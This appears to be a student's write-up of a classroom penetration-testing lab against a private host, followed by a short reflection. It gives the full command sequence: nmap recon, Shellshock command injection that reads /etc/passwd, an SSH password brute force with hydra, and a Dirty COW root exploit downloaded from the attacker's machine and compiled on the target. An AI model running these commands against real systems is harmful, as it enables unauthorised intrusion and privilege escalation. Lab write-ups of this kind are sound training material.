# activity 4.1

## RECON <br>
- Target for this activity is 10.0.5.23

`sudo nmap 10.0.5.23 -A -sV` <br>
`sudo nmap 10.0.5.23 -Pn -sV -p 1-100 `

Ports 22 and 80 are open. <br>
OpenSSH version 5.3 (protocol 2.0) was detected on port 22. <br>
Apache version 2.2.15 (CentOS 6.2) was detected on port 80. 

## NMAPtoCSV

- Install nmaptocsv: <br>
`sudo apt update` <br>
`sudo apt install python3-pip` <br>
`sudo pip install nmaptocsv` <br>

- Run NMAP with output to textfile <br>
`TARGET=10.0.5.23; sudo nmap -sT -sV --top-ports=100 $TARGET -Pn -oG top100.txt`

- Run nmaptoCSV command <br>
`nmaptocsv -i top100.txt -d ","`

- Copy output and then you can go to a google sheets and paste the nmap info into the csv file

## Vulnerability detection 

using what we found so far we could determine some possible vulnerabilites (use google/ exploitdb) 
on the cupcake website, go to server status report and the url relates to cgi-bin. we searched for cgi-bin vulnerabilities

## Vulnerability testing <br>
<br> `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23 <br>`
<br> `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23`

1st: runs whoami <br>
2nd: runs uname for kernal version

<br> `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/password" 10.0.5.23` <br>
<br> `sudo nmap -sV -p 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /var/www/cgi-bin/status" 10.0.5.23` <br>
<br>`sudo nmap -sV -p 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /sbin/ifconfig" 10.0.5.23`

1st: contents of /etc/passwd <br>
2nd: status cgi <br>
3rd:  ifconfig

## PASSWORD LIST BUILD <br>
`zcat /usr/share/wordlists/rockyou.txt.gz | grep -i samwise >> passwords.txt`<br>
`cat passwords.txt`

## Brute Forcing in

`hydra -l samwise -P passwords.txt 10.0.5.23 -t 4 ssh` 

`ssh samwise@10.0.5.23` <br>
`cat user-flag.txt`

## Escalating to root

**ON YOUR KALI BOX:** 
<br> `searchsploit -m 49839`
<br> `python3 -m http.server 8086`

**ON TARGET:**
<br> `cd ~`
<br> `mkdir tmp`
<br> `cd tmp`
<br> `wget http://<kali-box-ip>:8086/49839.c`
<br> `gcc 49839.c -o cow -lpthread -lcrypt`
<br> `<Prmopt for password>`
<br> `<Elevate to firefart>`
<br> `mv /tmp/passwd.bak /etc/passwd`

![image](https://user-images.githubusercontent.com/71150667/226811875-46f264d1-5448-445e-b455-73c4f12353d8.png)


# 4.1 reflection
I liked how we did the lab as a big class in week 4, the lab was long and I think doing it together definitely helped me grasp the concepts.